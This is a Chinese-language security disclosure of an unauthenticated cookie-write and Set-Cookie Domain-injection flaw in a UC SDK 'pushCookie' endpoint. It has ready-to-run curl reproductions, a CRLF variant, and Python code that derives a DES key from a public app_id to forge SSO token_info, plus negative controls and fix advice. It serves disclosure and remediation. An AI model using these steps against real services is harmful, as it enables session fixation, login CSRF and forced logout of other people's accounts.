# UC SDK pushCookie 未认证写入 SSO 令牌 Cookie + Set-Cookie Domain 属性注入

## 一、结论
`GET https://<uc-host>/v0.9/ucsdk/proxy/pushCookie?ssoToken=<任意值>&appTenantId=<任意>` 匿名可调用，服务端**不解析 ssoToken、不校验签名/来源**，原样写入：

```
Set-Cookie: <appTenantId>SSOPASSWORTAuthorization=<ssoToken 原值>; Max-Age=604800; Expires=<+7d>; Path=/; SameSite=None; Secure; HttpOnly
```

且 `ssoToken` 值未过滤，其中的 `; Domain=.<父域>` 被原样拼进 Set-Cookie，把 Cookie 作用域从单主机提升到整个父域（实测兄弟子域实际收到）。SameSite=None 使该写入可跨站发起 → **跨子域 SSO 会话固定 / 登录 CSRF / 强制下线**。

影响边界（重要，别夸大）：服务端鉴权仍以 `access_token + MAC` 判定，伪造 Cookie 不能冒用他人身份（见第六节阴性对照）。真实的升级路径在 pullCookie（JSONP + ACAO:* 回吐该 HttpOnly Cookie，另条记录）；本条只覆盖写入侧与属性注入。

## 二、前置条件
1. 能直连 UC SDK 主机（443）。本环境用独立 VPS 出口；平台出口/企业 CONNECT 代理常见 502 或 0 字节假阴性，必要时 `--noproxy '*'` + `--resolve` 钉 IP 保 SNI。
2. `pycryptodome`（仅用 DES-ECB）。
3. 不需要任何 Cookie / Authorization。验证者自有 UC 账号可选——该端点不做校验；只有要证明"token_info 内容与回读一致"时才需要一对自建 access_token/mac_key。

## 三、零认证获取 app_id（cookie 名前缀 + DES 密钥来源）
```bash
curl -sS 'https://<uc-host>/v0.9/ucsdk/proxy/getComponenets?code=https%3A%2F%2F<uc-host>%2Fpassport%2Flogin.html%3Fapp_id%3Dnd'
```
回显：
```json
{"callbackCount":0,"item":["news.web.101.com/nd", ...],"org_id":481036337156,"org_name":"ND","app_id":"nd481036337156"}
```
`app_id` 即后续 cookie 名前缀，也是 DES 密钥派生的唯一输入 —— 全公开、零认证。

## 四、最小复现：未认证写入 + 往返确认
```bash
# 1) 直接用垃圾值打，一发定性
curl -sS -D- -o /dev/null \
  'https://<uc-host>/v0.9/ucsdk/proxy/pushCookie?ssoToken=DUMMY&appTenantId=nd'
# -> HTTP/2 200
#    set-cookie: ndSSOPASSWORTAuthorization=DUMMY; Max-Age=604800; Path=/; SameSite=None; Secure; HttpOnly
#    body: null({"statusCode":1})
```
判据：响应头里出现**原样**的 DUMMY，且请求没带任何凭据。

```bash
# 2) 回读，证明客户端路径会把它当会话令牌取走
curl -sS -b 'ndSSOPASSWORTAuthorization=DUMMY' \
  'https://<uc-host>/v0.9/ucsdk/proxy/pullCookie?appId=<appId>'
# -> null({"code":"DUMMY"})
```
注意：值里的 `+` 在 query 解码时会变空格，比较时先 `unquote_plus` 反向还原。

## 五、Set-Cookie 属性注入（作用域提升）
```bash
curl -sS -D- -o /dev/null \
  'https://<uc-host>/v0.9/ucsdk/proxy/pushCookie?ssoToken=DD%3B%20Domain%3D.<父域>%3B%20Path%3D%2F&appTenantId=probe31711'
# -> set-cookie: probe31711SSOPASSWORTAuthorization=DOMAINPROBE31711; Domain=.<父域>; Path=/; Max-Age=604800; ...; SameSite=None; Secure; HttpOnly
```
随后用同一 cookie jar 请求兄弟子域并抓请求头：
```bash
curl -sS --trace-ascii /dev/stdout -b jar.txt 'https://a.<父域>/'
# trace 中出现: cookie: probe31711SSOPASSWORTAuthorization=DOMAINPROBE31711
```
即写入的 cookie 已在**所有子域**生效，攻击者一次请求即可固定任一子域的 SSO 槽位。

CRLF 变体（**只算同头属性注入，不是响应拆分**）：
```bash
ssoToken=X%0D%0ASet-Cookie:%20injected=1
# -> 单条 set-cookie: ...SSOPASSWORTAuthorization=X Set-Cookie: injected=1; Max-Age=...
```
CR/LF 被替换为空格，注入内容留在同一条头内。`appTenantId` 侧不含 `;`，含则 500 `Cookie name [...] is a reserved token`。

## 六、离线构造任意 token_info（会话固定 / 登录 CSRF 的核心）
密钥推导（对应 UC-SDK `getOSAndBrowserKey()`：appId 存在时直接以 appId 为熵源）：
```python
import base64
from Crypto.Cipher import DES

def des_ecb_b64(key: bytes, plain: bytes) -> bytes:
    k = key[:8].ljust(8, b"\x00")
    ct = DES.new(k, DES.MODE_ECB).encrypt(plain)
    return base64.b64encode(ct)

app_id = b"nd481036337156"
k1 = des_ecb_b64(app_id, app_id)          # K1 = base64(DES-ECB(key=appId, pt=appId))

# token_info 字段顺序：access_token$$refresh_token$$mac_key$$user_id$$diff
token_info = b"<access_token>$$<refresh_token>$$<mac_key>$$<user_id>$$0"
pt = token_info.ljust(480, b"\x00")        # 实测密文 640 base64 字符 = 480 字节明文
sso = des_ecb_b64(k1, pt)                  # 这就是要 push 的 ssoToken
print(sso.decode())
```
push 该 ssoToken（`appTenantId=<appId>`）→ 受害者浏览器里就固化了攻击者定义的那份 token_info；受害者后续在任一子域登录/操作会落进攻击者账号（登录 CSRF），或覆写其原 Cookie 造成强制下线。

回读校验（逐字段对齐 = 构造正确）：
```bash
curl -sS -b "<appId>SSOPASSWORTAuthorization=$(cat sso.txt)" \
  'https://<uc-host>/v0.9/ucsdk/proxy/pullCookie?appId=<appId>'
# 取回后：DES-ECB-decrypt(base64decode(K1), base64decode(code)) -> access_token$$refresh_token$$<mac_key>$$<user_id>$$0
```
实测解出 `access_token$$refresh_token$$<REDACTED>$$<USER_ID>$$0`，逐字段与输入一致。

会话可用性（若要继续往"活会话"推进）：`MAC = base64(HMAC-SHA256(nonce + "\n" + METHOD + "\n" + path + "\n" + host, mac_key))`，`POST /v0.9/ucsdk/proxy/checkToken` 返回 `200 {"code":"success"}` 即为有效活令牌；同名签名可被同集群网关接受。

## 七、阴性对照（必做，防止误判成身份冒用）
```bash
curl -sS -X POST 'https://<uc-host>/v0.9/ucsdk/proxy/users/actions/query' \
  -H 'Content-Type: application/json' \
  -b '<appId>SSOPASSWORTAuthorization=<含 user_id=受害者 的伪造密文>' \
  -d '{"mac":"AAAA","user_id":"<受害者 id>"}'
# -> {"error_code":"mac_error"}

# checkToken：本人 access_token + 假 mac
# -> {"code":"SDK/unvalid token"}
```
服务端不采信 Cookie 里的 user_id，身份由 access_token + MAC 决定。因此：
- **成立**：未认证写入 Cookie、Set-Cookie 属性注入、跨子域投递、会话固定/登录 CSRF/强制下线。
- **不成立**：仅靠伪造 Cookie 冒用其他账号。
- 另一条已验证的阴性：`callback` 参数按合法标识符反射，`alert(1)` 被 HTML 转义（无输出编码问题）。

## 八、修复建议
1. pushCookie 禁止匿名，校验服务端签发的带时效令牌（HMAC + 过期 + 绑定来源/会话），不再"原样落盘"。
2. 严格白名单校验 ssoToken：拒绝 `;`、CR/LF、逗号等 Set-Cookie 分隔/属性字符，改用框架的 cookie 序列化 API。
3. Set-Cookie 的 `Domain` 不得由客户端输入派生；禁止跨主机属性注入。
4. Cookie 改 `SameSite=Lax/Strict` + `__Host-` 前缀（会强制走同站、禁 Domain 属性），令牌加密改用服务端高熵密钥而非 appId 派生。
5. pullCookie 停止回吐 Cookie、移除 JSONP、加来源/CSRF 校验（详见同源另一条 JSONP 记录）。

## 九、复现步骤简表（照着走）
| # | 动作 | 期望回显 | 证明了什么 |
|---|---|---|---|
| 1 | GET getComponenets?code=... | 200 + `app_id` / `org_id` | 零认证拿到 cookie 名前缀与密钥源 |
| 2 | GET pushCookie?ssoToken=DUMMY&appTenantId=nd（无凭据） | 200 + `set-cookie: ndSSOPASSWORTAuthorization=DUMMY; ... SameSite=None` | 未认证写入成立 |
| 3 | ssoToken 内嵌 `; Domain=.<父域>` | Set-Cookie 出现 Domain；兄弟子域收到该 Cookie | 属性注入 / 跨子域成立 |
| 4 | 构造 token_info → K1 加密 → push → pullCookie 回读 | 同一密文，K1 解密字段一致 | 客户端采纳、固定任意 token_info |
| 5 | 伪造 cookie 调 users/actions/query | `{"error_code":"mac_error"}` | 阴性：不能冒用他人身份 |
